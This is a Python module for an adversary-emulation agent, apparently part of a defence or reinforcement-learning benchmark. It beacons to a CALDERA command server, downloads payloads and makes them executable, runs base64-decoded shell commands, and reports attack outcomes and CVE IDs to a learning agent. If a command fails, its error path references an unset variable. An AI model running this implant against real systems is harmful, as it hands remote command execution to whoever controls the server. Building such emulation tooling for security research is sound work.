from base64 import b64decode, b64encode
from datetime import datetime
from json import dumps, loads
from os import getpid
from pathlib import Path
from platform import system
from socket import gethostname
from stat import (
    S_IRGRP,
    S_IRUSR,
    S_IWGRP,
    S_IWUSR,
    S_IXUSR,
)
from subprocess import check_output
from time import sleep
from typing import Any, Self

from bs4 import BeautifulSoup
from pydantic import BaseModel, Field, field_validator
from requests import Timeout, get, post
from yaml import dump, safe_load

from . import ATTACK_LOG_PATH, CALDERA_SERVER, LOGGER, RL_AGENT_URL, ZONE_INFO
from .commands import COMMANDS


class AttackerReport(BaseModel):
    timestamp: datetime = Field(
        ...,
        description="Timestamp of the attack",
    )
    cve: str = Field(
        ...,
        description="CVE ID of the attack",
    )
    success: bool = Field(
        ...,
        description="Whether the attack was successful",
    )
    exploitation_difficulty: float = Field(
        ...,
        description="Difficulty of the attack between 0 and 1",
    )

    @field_validator("exploitation_difficulty")
    @classmethod
    def check_exploitation_difficulty_range(cls, v: int) -> int:
        max_difficulty = 1
        if not 0 <= v <= max_difficulty:
            msg = "Exploitation difficulty must be 0-1"
            raise ValueError(msg)
        return v

    def to_dict(self: Self) -> dict[str, Any]:
        """Convert to dict.

        Returns:
            dict: Dictionary representation of the attacker report.
        """
        return {
            "timestamp": self.timestamp.isoformat(),
            "cve": self.cve,
            "success": self.success,
            "exploitation_difficulty": self.exploitation_difficulty,
        }


class CalderaAgentLoop:
    def __init__(self: Self, profile: dict):
        self.profile = profile
        self.file_download_endpoint = "/file/download"
        self.file_download_url = (
            self.profile["server"].split("/weather")[0] + self.file_download_endpoint
        )

    def start(self: Self) -> None:
        """
        Agent loop operation:
        - Send beacon: where possible results are sent to server and next instructions retrieved.
        - Instructions executed, results stored.
        - Sleep for set time each iteration (specified in agent configuration).
        """

        self.profile["results"] = []
        LOGGER.info(f"Sending beacon for {self.profile.get('paw', 'unknown')}")
        while True:
            try:
                self._get_next_instructions()
                self._handle_instructions()
                loop_sleep_time = self.instructions["sleep"]
                LOGGER.info(f"Agent loop sleeping for {loop_sleep_time}s")
                sleep(loop_sleep_time)  # Agent sleep timer (min, max)

            except Exception as e:  # noqa: BLE001
                LOGGER.error(f"Operation loop error: {e}")
                sleep(30)

    def _get_next_instructions(self: Self) -> None:
        beacon = post(
            self.profile["server"],
            data=self._encode_string(dumps(self.profile)),
            timeout=60,
        )
        self.profile["results"].clear()
        results = BeautifulSoup(beacon.content, "html.parser").find(id="instructions")
        if results is None:
            msg = "No instructions received from server"
            raise Exception(msg)  # noqa: TRY002

        self.instructions = loads(self._decode_bytes(results.contents[0]))  # type: ignore[attr-defined]

    def _handle_instructions(self: Self) -> None:
        self.profile["paw"] = self.instructions["paw"]
        for i in loads(self.instructions["instructions"]):
            instruction = loads(i)
            if instruction["payloads"]:
                self._download_payloads(instruction["payloads"])
            self._execute_instruction(instruction=instruction)
            LOGGER.info(
                f"Sleeping for inter-instruction jitter of {instruction['sleep']}s"
            )
            sleep(instruction["sleep"])  # Operation -> Jitter (min, max)

    def _execute_instruction(self: Self, instruction: dict) -> None:
        cmd = self._decode_bytes(instruction["command"])

        execution_timestamp = datetime.now(tz=ZONE_INFO)

        # LOGGER.info(f"Execution timestamp: {execution_timestamp.isoformat()}")
        # LOGGER.info(f"Executing command (encoded): {instruction['command']}")
        LOGGER.info(f"Executing command (decoded): {cmd}")
        try:
            output = check_output(  # noqa: S602
                cmd,
                shell=True,
                timeout=instruction["timeout"],
            )
            success = True

        except Exception:  # noqa: BLE001
            success = False

        self._notify_rl_agent(
            success=success,
            timestamp=execution_timestamp,
            instruction=instruction,
        )

        self.profile["results"].append(
            {
                "output": self._encode_string(output.decode("utf-8", errors="ignore")),
                "pid": getpid(),
                "status": 0,
                "id": instruction["id"],
                "agent_reported_time": execution_timestamp.strftime(
                    "%Y-%m-%dT%H:%M:%SZ"
                ),
            }
        )

    def _increment_attack_log(
        self: Self,
        *,
        success: bool,
    ) -> None:
        """Log successful / failed attacks in a file that can be read by the benchmark scripts."""

        # If file does not exist, create it
        if not ATTACK_LOG_PATH.exists():
            LOGGER.info("Creating attack log...")
            with ATTACK_LOG_PATH.open("w") as f:
                dump({"successful_attacks": 0, "failed_attacks": 0}, f)
            ATTACK_LOG_PATH.chmod(mode=0o777)

        # Increment successful / failed attacks
        LOGGER.info("Incrementing attack log...")
        with ATTACK_LOG_PATH.open("r") as f:
            contents = safe_load(f)

        with ATTACK_LOG_PATH.open("w") as f:
            if success:
                contents["successful_attacks"] += 1
            else:
                contents["failed_attacks"] += 1

            dump(contents, f)

    def _notify_rl_agent(
        self: Self,
        success: bool,  # noqa: FBT001
        timestamp: datetime,
        instruction: dict,
    ) -> None:
        """Notify the RL agent of the attack.

        Args:
            success (bool): Whether or not the attack was successful.
            instruction (dict): The instruction that was executed.
        """

        report = AttackerReport(
            cve="",
            exploitation_difficulty=0.0,
            success=success,
            timestamp=timestamp,
        )

        for command in COMMANDS:
            if command.encoded_command == instruction["command"]:
                self._increment_attack_log(success=report.success)

                report.cve = command.cve
                report.exploitation_difficulty = command.exploitation_difficulty
                LOGGER.info("Sending report to RL agent...")

                try:
                    response = post(
                        url=RL_AGENT_URL,
                        data=dumps({"attacker_report": report.to_dict()}),
                        timeout=60,
                        headers={"Content-Type": "application/json"},
                    )
                    if response.status_code != 200:  # noqa: PLR2004
                        LOGGER.error(
                            f"Failed to send report to RL agent: {str(response.content, encoding='utf-8')}"
                        )
                        return
                except Timeout as e:
                    LOGGER.exception("Post request timed out", exc_info=e)
                    return

                LOGGER.info("Report sent")

    def _download_payloads(self: Self, payloads: str) -> None:
        for p in payloads:
            r = get(self.file_download_url, headers={"file": p}, timeout=60)
            payload_path = Path(r.headers["FILENAME"])
            with payload_path.open("w") as fh:
                fh.write(r.content.decode("utf-8"))
            payload_path.chmod(
                mode=S_IXUSR ^ S_IRUSR ^ S_IWUSR ^ S_IRGRP ^ S_IWGRP,
            )

    @staticmethod
    def _decode_bytes(s: str) -> str:
        return b64decode(s).decode("utf-8", errors="ignore").replace("\n", "")

    @staticmethod
    def _encode_string(s: str) -> str:
        return str(b64encode(s.encode()), "utf-8")


if __name__ == "__main__":
    try:
        CalderaAgentLoop(
            profile={
                "server": CALDERA_SERVER,
                "host": gethostname(),
                "platform": system().lower(),
                "executors": ["sh"],
                "pid": getpid(),
            }
        ).start()
    except Exception as e:  # noqa: BLE001
        LOGGER.error(f"Caldera server not available at {CALDERA_SERVER}, or: {e}")
